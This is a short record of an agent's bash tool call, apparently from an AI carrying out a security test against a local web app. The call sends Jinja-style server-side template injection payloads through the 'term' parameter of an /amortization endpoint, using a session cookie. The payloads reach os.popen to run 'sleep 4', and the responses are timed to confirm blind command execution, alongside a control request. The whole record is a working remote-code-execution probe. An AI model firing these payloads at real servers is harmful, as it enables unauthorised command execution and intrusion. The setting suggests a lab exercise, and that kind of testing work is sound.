# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","accepted-exit-codes":"0","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"C='session=eyJ1c2VyX2lkIjoxfQ.aw46kw.TU9a2N1LyWBODcM_IBJdw-bqvy4'\nB='http://127.0.0.1:32932'\nP1=\"cycler.__init__.__globals__.os.popen('sleep 4').read()\"\necho '=== sleep via cycler chain ==='\ncurl -s -o /tmp/c1.txt -w 'code=%{http_code} time=%{time_total}\\n' -G \"$B/amortization\" --data-urlencode \"term=$P1\" -H \"Cookie: $C\"\nP2=\"lipsum.__globals__.os.popen('sleep 4').read()\"\ncurl -s -o /tmp/c2.txt -w 'code=%{http_code} time=%{time_total}\\n' -G \"$B/amortization\" --data-urlencode \"term=$P2\" -H \"Cookie: $C\"\necho '=== control: term=cycler ==='\ncurl -s -o /tmp/c3.txt -w 'code=%{http_code} time=%{time_total}\\n' -G \"$B/amortization\" --data-urlencode 'term=cycler' -H \"Cookie: $C\"","timeout":90},"identifier":"time_based_cycler"}
```

